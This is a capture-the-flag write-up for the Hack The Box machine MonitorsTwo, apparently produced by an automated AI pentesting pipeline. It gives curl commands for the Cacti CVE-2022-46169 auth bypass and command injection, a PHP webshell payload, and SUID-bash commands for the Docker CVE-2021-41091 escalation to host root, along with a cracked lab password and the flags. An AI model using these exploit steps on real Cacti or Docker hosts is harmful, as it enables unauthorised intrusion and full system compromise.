# MonitorsTwo (HTB machine 539)

- **Difficulty** 37 (Easy), Linux
- **Started** 2026-11-26T20:20:23Z, IP `10.129.228.231`
- **ArTeX task** 68
- **User flag** `b1a9b7a659a24f5e7d3f65c1d06971d7` — accepted
- **Root flag** `e73f254c8836c97eb89a8d462d2e0ee0` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 64 blobs referencing `10.129.228.231`.
- ArTeX task `68`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Cacti remote_agent.php unauthenticated auth bypass + command injection (CVE-2022-46169) (finding #132, `command_injection`)
  - **high** — Docker overlay2 0701 permission flaw (CVE-2021-41091) leads to host root via SUID bash in container upperdir (finding #133, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.231, port 80/tcp (nginx/1.18.0 (Ubuntu), X-Powered-By: PHP/7.4.33), Cacti web root /var/www/html (file timestamps dated Aug 14 2022, consistent with Cacti 1.2.22; exact version not independently pinned). (finding #132)
- Vulnerable endpoint: GET /remote_agent.php — unauthenticated; auth gate defeated by X-Forwarded-For: 127.0.0.1. (finding #132)
- Vulnerable parameter: poller_id on action=polldata (combined with host_id, local_data_ids[0]). (finding #132)
- Privilege obtained: www-data (uid 33) inside container 50bca5e748b0 / 172.19.0.3. (finding #132)
- Related but separate finding: #882 (SUID capsh → overlay2 upperdir SUID bash → host root) — reported independently, not merged here. (finding #132)
- Host: 10.129.228.231 (monitorstwo), Ubuntu 20.04.6 LTS, kernel 5.4.0-147-generic. (finding #133)
- Package: Docker 20.10.5+dfsg1, build 55c4c88 (vulnerable range, fixed in 20.10.9). (finding #133)
- Paths: /var/lib/docker (drwx--x--x, 0711), /var/lib/docker/overlay2 (drwx-----x, 0701), and every /var/lib/docker/overlay2/<id>/diff upperdir reachable by traversal (e.g. <hex omitted>). (finding #133)
- Containers: all overlay2-backed containers on the host (the Cacti web/DB containers were used here). (finding #133)
- Prerequisite account: local user marcus (uid 1000), password funkymonkey recovered from the Cacti user_auth table hash <hash omitted> (finding #133)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #132 (critical, `command_injection`) — Cacti remote_agent.php unauthenticated auth bypass + command injection (CVE-2022-46169)**
- **Attack path:** The Cacti instance exposed on http://10.129.228.231/ is vulnerable to CVE-2022-46169: remote_agent.php accepts requests without authentication whenever the client address check can be spoofed with an X-Forwarded-For: 127.0.0.1 header, and once admitted the poller_id parameter of action=polldata is concatenated into a shell command without escaping, giving unauthenticated remote command execution as www-data inside the Cacti container (50bca5e748b0, 172.19.0.3).
- **Reproduction / commands:** (1) Confirm Cacti is present and remote_agent.php is reachable unauthenticated: curl -s --noproxy '*' -i http://10.129.228.231/remote_agent.php → HTTP/1.1 200 OK, body Unknown Agent Request. (2) Bypass the client_addr check and read poller data (proves authenticated code path without credentials): curl -s --noproxy '*' "http://10.129.228.231/remote_agent.php?action=polldata&local_data_ids%5B0%5D=6&host_id=1&poller_id=1" -H 'X-Forwarded-For: 127.0.0.1' → … (3) Inject a shell command through poller_id to write a file into the webroot: then curl -s --noproxy '*' http://10.129.228.231/xx.txt → pwned_poller. (4) Escalate the blind injection to clean interactive command execution by writing a webshell with the same primitive (base64 payload of <?php system($_GET['c']); ?> into /var/www/html/s.php), then: curl -s --noproxy '*' "http://10.129.228.231/s.php?c=id%3Bhostname" → …

**Finding #133 (high, `privilege_escalation`) — Docker overlay2 0701 permission flaw (CVE-2021-41091) leads to host root via SUID bash in container upperdir**
- **Attack path:** /var/lib/docker is 0711 and /var/lib/docker/overlay2 is 0701 on the MonitorsTwo host (Docker 20.10.5+dfsg1), so an unprivileged local user (marcus) can traverse into the diff upperdir of any container layer and execute a root-owned SUID binary stored there. Using the container-root shell obtained through the Cacti RCE (finding #132), a SUID bash was planted in the Cacti container's own upperdir; executing it from the host as marcus yielded euid=0(root) and /root/root.txt. This is the overlay2 permission flaw CVE-2021-41091 (fixed in Docker 20.10.9).
- **Reproduction / commands:** (1) Confirm the vulnerable permission layout and Docker version from the host as marcus: ls -ld /var/lib/docker /var/lib/docker/overlay2; docker --version → drwx--x--x ... /var/lib/docker, drwx-----x ... /var/lib/docker/overlay2, Docker version 20.10.5+dfsg1. (2) Identify the container's writable upperdir from inside the container (via the webshell): grep -m1 overlay /proc/self/mountinfo → upperdir=/var/lib/docker/overlay2/<hex omitted>/diff. (3) As www-data inside the container, use the SUID /sbin/capsh (present in the image, -rwsr-xr-x root root) to become euid 0 inside the container and plant a SUID copy of bash into the container's own upperdir: /sbin/capsh -- -p -c 'id; cp /bin/bash /tmp/bash; chmod 4755 … (4) From the host as marcus, traverse the 0701 overlay2 directory to that same file and execute it with -p (preserve euid): /var/lib/docker/overlay2/<hex omitted>/diff/tmp/bash -p -c 'id; cat /root/root.txt' → uid=1000(marcus) gid=1000(marcus) euid=0(root) …

### Privilege escalation

- **Finding #133 (high) — Docker overlay2 0701 permission flaw (CVE-2021-41091) leads to host root via SUID bash in container upperdir:** /var/lib/docker is 0711 and /var/lib/docker/overlay2 is 0701 on the MonitorsTwo host (Docker 20.10.5+dfsg1), so an unprivileged local user (marcus) can traverse into the diff upperdir of any container layer and execute a root-owned SUID binary stored there. Using the container-root shell obtained through the Cacti RCE (finding #132), a SUID bash was planted in the Cacti container's own upperdir; executing it from the host as marcus yielded euid=0(root) and /root/root.txt. …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 539).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=68` has status `done`, completed `2026-11-26T20:27:11.924507+00:00`.
- Findings recorded for this task: 2 (finding IDs #132, #133).
- Measured impact recorded in finding reports: #132: 3 of 3 command-injection payload variants executed successfully; 5 of 5 attacker requests returned attacker-controlled content (data read, file write, id/hostname, config.php, SQL dump). Zero requests were blocked or filtered. Arbitrary file write confirmed in the document root … | #133: 1 of 1 host executions of the planted SUID binary returned uid=1000(marcus) euid=0(root) and printed the 32-hex-char root flag <hex omitted> (file /root/root.txt, directory mode 0700, unreadable before escalation). 1 of 1 SUID-plant attempt inside the container (/sbin/capsh …

### Source references

- Queue entry: `notes/queue.json` (id 539, slug `monitorstwo-539`, state `solved`, retired `true`).
- Task record: `data/tasks/68/` (1 files; task name `HTB MonitorsTwo (10.129.228.231)`).
- Local ARTEX task DB findings: #132, #133.
- Captured transcripts: `data/transcripts/conv-133.jsonl`, `data/transcripts/conv-134.jsonl`, `data/transcripts/exp68-planner.jsonl`, `data/transcripts/exp68-worker-i878.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 64 blobs referencing `10.129.228.231`.
- Historical ARTEX run log: `.work/logs/box-539.log` (main checkout).
